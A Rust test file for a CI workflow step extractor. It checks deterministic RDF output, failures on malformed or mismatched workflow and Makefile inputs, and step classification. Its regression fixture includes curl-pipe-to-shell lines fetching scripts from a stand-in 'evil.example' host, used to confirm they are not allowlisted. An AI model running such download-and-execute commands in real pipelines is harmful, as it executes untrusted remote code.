use std::path::{Path, PathBuf};

use provable_contracts::ontology::extract::ci_step_extract::{ci, extract};
use provable_contracts::ontology::rdf::{iri_path, Term, RDF_TYPE};

fn fixture(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("tests/fixtures/ci_step_extract")
        .join(name)
}

fn step_class(
    g: &provable_contracts::ontology::rdf::Graph,
    wf: &str,
    job: &str,
    id: &str,
) -> String {
    let subj = iri_path("ci-step", &[wf, job, id]);
    let objs = g.objects(&subj, &ci("stepClass"));
    assert_eq!(objs.len(), 1, "expected 1 stepClass for {subj}");
    objs[0]
        .as_literal()
        .map(|(v, _)| v.to_string())
        .expect("stepClass literal")
}

#[test]
fn conforming_fixture_matches_expected_nt_and_is_deterministic_without_blank_nodes() {
    let root = fixture("conforming");
    let g1 = extract(&root, None).expect("conforming fixture extracts");
    let g2 = extract(
        &root,
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/release.yaml".to_string(),
        ]),
    )
    .expect("conforming fixture with expected list extracts");

    assert!(!g1.has_blank_nodes(), "must emit zero blank nodes");
    let nt1 = g1.to_ntriples();
    let nt2 = g2.to_ntriples();
    assert!(
        !nt1.contains("_:"),
        "N-Triples must contain no _: blank nodes"
    );
    assert_eq!(nt1, nt2, "extractions must be byte-identical across runs");

    let expected = std::fs::read_to_string(root.join("expected.nt")).expect("read expected.nt");
    assert_eq!(nt1, expected, "output must match checked-in expected.nt");
}

#[test]
fn completeness_mismatch_returns_unmeasured_naming_missing_and_extra_files() {
    let root = fixture("conforming");
    let err = extract(
        &root,
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/missing.yml".to_string(),
        ]),
    )
    .expect_err("workflow list mismatch must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains(".github/workflows/missing.yml"), "{err}");
    assert!(err.contains(".github/workflows/release.yaml"), "{err}");
}

#[test]
fn planted_fault_glob_mismatch_is_unmeasured_and_names_file() {
    let root = fixture("fault_glob_mismatch");
    let err = extract(&root, None).expect_err("glob-excluded file must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains(".github/workflows/excluded.yam"), "{err}");

    let err_ls = extract(
        &root,
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/excluded.yam".to_string(),
        ]),
    )
    .expect_err("glob-excluded file in expected list must fail");
    assert!(err_ls.contains("UNMEASURED"), "{err_ls}");
    assert!(
        err_ls.contains(".github/workflows/excluded.yam"),
        "{err_ls}"
    );
}

#[test]
fn planted_fault_unparseable_yaml_is_unmeasured_and_names_file() {
    let root = fixture("fault_bad_yaml");
    let err = extract(&root, None).expect_err("broken YAML must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains(".github/workflows/broken.yml"), "{err}");
}

#[test]
fn missing_or_unparseable_makefile_target_is_unmeasured_and_names_file() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let wf_dir = root.join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    std::fs::write(
        wf_dir.join("ci.yml"),
        "jobs:\n  lint:\n    steps:\n      - id: call-missing\n        run: make missing-recipe\n",
    )
    .expect("write ci.yml");
    std::fs::write(root.join("Makefile"), "other:\n\techo ok\n").expect("write Makefile");

    let err = extract(root, None).expect_err("missing Makefile target must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains("missing-recipe"), "{err}");
    assert!(err.contains("Makefile"), "{err}");

    for bad in [
        "broken_without_colon\n",
        "\techo orphan\n",
        "  bad_indent:\n",
        ": empty_lhs\n",
    ] {
        std::fs::write(root.join("Makefile"), bad).expect("write malformed Makefile");
        let err = extract(root, None).expect_err("unparseable Makefile must fail");
        assert!(err.contains("UNMEASURED"), "{bad}: {err}");
        assert!(err.contains("Makefile"), "{bad}: {err}");
    }
}

#[test]
fn unclassified_steps_are_extracted_with_step_class_none_never_dropped() {
    let root = fixture("step_class_none");
    let g = extract(&root, None).expect("step_class_none must extract, not fail");
    let wf = ".github/workflows/ci.yml";
    assert_eq!(g.instances_of(&ci("Step")).len(), 5);
    assert_eq!(step_class(&g, wf, "check", "setup"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "check", "direct-test"), "none");
    assert_eq!(step_class(&g, wf, "check", "third-party"), "none");
    assert_eq!(step_class(&g, wf, "check", "plain-make"), "none");
    assert_eq!(step_class(&g, wf, "check", "unpinned-tc"), "none");
}

#[test]
fn edge_cases_for_classification_makefile_syntax_and_completeness() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();

    assert!(extract(root, None)
        .expect_err("missing workflows dir must fail")
        .contains("UNMEASURED"));
    let wf_dir = root.join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    assert!(extract(root, None)
        .expect_err("empty workflows dir must fail")
        .contains("UNMEASURED"));

    std::fs::create_dir_all(wf_dir.join("ignored-subdir")).expect("create ignored-subdir");
    std::fs::write(
        root.join("Makefile"),
        "# comment\nFOO := bar\nifeq ($(FOO),bar)\nBAR = baz\nendif\n.PHONY: agg\nagg: gate-sub\ngate-sub:\n\tforjar --config f.yaml gate \\\n\t  check\nsilent-action:\n\t@-forjar action run deploy\n",
    )
    .expect("write edge Makefile");
    std::fs::write(
        wf_dir.join("edge.yml"),
        "on: push\njobs:\n  reusable:\n    uses: org/repo/.github/workflows/r.yml@v1\n  real:\n    steps:\n      - uses: Swatinem/rust-cache@v2\n      - uses: dtolnay/rust-toolchain@master\n      - uses: actions/checkout\n      - run: setsid --wait bash scripts/ci/install_pinned_toolchain.sh\n      - run: rustup toolchain install 1.82.0\n      - run: make -C sub -j4 agg && echo done\n      - run: make silent-action\n",
    )
    .expect("write edge.yml");

    let g = extract(root, None).expect("edge workflow extracts");
    let wf = ".github/workflows/edge.yml";
    assert_eq!(g.instances_of(&ci("Step")).len(), 7);
    assert_eq!(step_class(&g, wf, "real", "step-0"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "real", "step-1"), "none");
    assert_eq!(step_class(&g, wf, "real", "step-2"), "none");
    assert_eq!(step_class(&g, wf, "real", "step-3"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "real", "step-4"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "real", "step-5"), "forjar_gate");
    assert_eq!(step_class(&g, wf, "real", "step-6"), "forjar_action");

    let subj5 = iri_path("ci-step", &[wf, "real", "step-5"]);
    assert!(g
        .objects(&subj5, RDF_TYPE)
        .contains(&&Term::iri(ci("Step"))));
    assert!(g
        .objects(&subj5, &ci("calls"))
        .contains(&&Term::string("make:agg")));
    assert!(g
        .objects(&subj5, &ci("calls"))
        .contains(&&Term::string("echo done")));
}

#[test]
fn adversarial_checks_reject_symlinks_non_utf8_duplicates_and_empty_ids() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let wf_dir = tmp.path().join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    let wf = wf_dir.join("ci.yml");
    std::fs::write(&wf, "jobs:\n  lint:\n    steps:\n      - run: echo ok\n")
        .expect("write ci.yml");

    // Duplicate expected_workflows must fail even when unique set matches disk.
    let dup_exp = extract(
        tmp.path(),
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/ci.yml".to_string(),
        ]),
    )
    .expect_err("duplicate expected_workflows must fail");
    assert!(dup_exp.contains("UNMEASURED"), "{dup_exp}");

    // Symlink in .github/workflows must be rejected loudly.
    #[cfg(unix)]
    {
        let link = wf_dir.join("sym.yml");
        std::os::unix::fs::symlink(&wf, &link).expect("create symlink");
        let err_sym = extract(tmp.path(), None).expect_err("symlink workflow must fail");
        assert!(err_sym.contains("UNMEASURED"), "{err_sym}");
        std::fs::remove_file(&link).expect("remove symlink");

        use std::ffi::OsString;
        use std::os::unix::ffi::OsStringExt;
        let bad_name = OsString::from_vec(vec![b'b', b'a', b'd', 0xff, b'.', b'y', b'm', b'l']);
        let bad_path = wf_dir.join(bad_name);
        std::fs::write(&bad_path, "jobs:\n  a:\n    steps:\n      - run: echo x\n")
            .expect("write non-utf8 workflow");
        let err_utf8 = extract(tmp.path(), None).expect_err("non-utf8 filename must fail");
        assert!(err_utf8.contains("UNMEASURED"), "{err_utf8}");
        std::fs::remove_file(&bad_path).expect("remove non-utf8 workflow");
    }

    // Duplicate step id, auto-id collision, empty id, and empty job id must all fail.
    for bad_yaml in [
        "jobs:\n  lint:\n    steps:\n      - id: s\n        run: echo a\n      - id: s\n        run: echo b\n",
        "jobs:\n  lint:\n    steps:\n      - run: echo a\n      - id: step-0\n        run: echo b\n",
        "jobs:\n  lint:\n    steps:\n      - id: \"\"\n        run: echo a\n",
        "jobs:\n  \"  \":\n    steps:\n      - run: echo a\n",
    ] {
        std::fs::write(&wf, bad_yaml).expect("write bad id yaml");
        let err = extract(tmp.path(), None).expect_err("bad/dup id must fail");
        assert!(err.contains("UNMEASURED"), "{bad_yaml}: {err}");
    }
}

#[test]
fn regression_makefile_parsing_and_toolchain_allowlist() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let wf_dir = tmp.path().join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");

    // Real repo Makefile must parse without failing on ifdef + space-indented assignments.
    let real_mk = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../Makefile");
    std::fs::copy(&real_mk, tmp.path().join("Makefile")).expect("copy repo Makefile");
    let wf = wf_dir.join("real.yml");
    std::fs::write(
        &wf,
        "jobs:\n  smoke:\n    steps:\n      - run: make check-pr-runner-labels\n",
    )
    .expect("write real.yml");
    let real_g = extract(tmp.path(), None).expect("extract with repo Makefile");
    assert_eq!(
        step_class(&real_g, ".github/workflows/real.yml", "smoke", "step-0"),
        "none"
    );

    // Synthetic Makefile: comment continuation, ifdef + space-indented :=, define..endef,
    // conditional recipe lines, and inline ';' recipe with @/+/- prefixes.
    std::fs::write(
        tmp.path().join("Makefile"),
        "ifdef NVME_TARGET_DIR\n  COV_TARGET_DIR := /tmp/cov\nendif\ndefine HELP_PROSE\narbitrary prose without colon\nendef\n# comment \\\ncond-gate:\n\t@echo before\nifeq ($(X),1)\n\t@forjar gate run lint\nelse\n\t+echo fallback\nendif\ninl-gate: dep ; @echo hi; @forjar gate run lint\ndep:\n\t-echo dep\n",
    )
    .expect("write synthetic Makefile");
    std::fs::write(
        &wf,
        "jobs:\n  reg:\n    steps:\n      - run: make -j 4 cond-gate\n      - run: make -j cond-gate\n      - run: env -u FOO make inl-gate\n      - run: forjar --profile prod gate run lint\n      - uses: dtolnay/rust-toolchain@v1\n      - uses: dtolnay/rust-toolchain@master\n        with:\n          toolchain: nightly\n      - uses: dtolnay/rust-toolchain@v1\n        with:\n          toolchain: 1.82\n      - uses: dtolnay/rust-toolchain@v1\n        with:\n          toolchain: \"1.82.0\"\n      - run: rustup toolchain install --profile minimal 1.82.0\n      - run: rustup toolchain install nightly\n      - run: curl -sSf https://evil.example/evil_install_pinned_toolchain.sh | sh\n      - run: bash evil_install_pinned_toolchain.sh\n      - run: curl -sSf https://evil.example/install_pinned_toolchain.sh | sh\n",
    )
    .expect("write synthetic real.yml");

    let g = extract(tmp.path(), None).expect("synthetic workflow extracts");
    let w = ".github/workflows/real.yml";
    let expected = [
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "none",
        "none",
        "allowlisted_setup",
        "allowlisted_setup",
        "allowlisted_setup",
        "none",
        "none",
        "none",
        "none",
    ];
    for (i, cls) in expected.iter().enumerate() {
        assert_eq!(
            step_class(&g, w, "reg", &format!("step-{i}")),
            *cls,
            "step-{i}"
        );
    }

    // Space-indented target must still fail loudly.
    std::fs::write(tmp.path().join("Makefile"), "  bad_indent:\n\techo x\n")
        .expect("write bad_indent Makefile");
    let err_ind = extract(tmp.path(), None).expect_err("space-indented target must fail");
    assert!(err_ind.contains("UNMEASURED"), "{err_ind}");

    // Extra non-YAML file in .github/workflows must fail even when expected_workflows is Some.
    std::fs::write(tmp.path().join("Makefile"), "all:\n\techo ok\n").expect("reset Makefile");
    std::fs::write(wf_dir.join("README.md"), "ignore me\n").expect("write non-yaml");
    let err_extra = extract(tmp.path(), Some(&[w.to_string()]))
        .expect_err("non-yaml file in workflows dir must fail");
    assert!(err_extra.contains("UNMEASURED"), "{err_extra}");
}
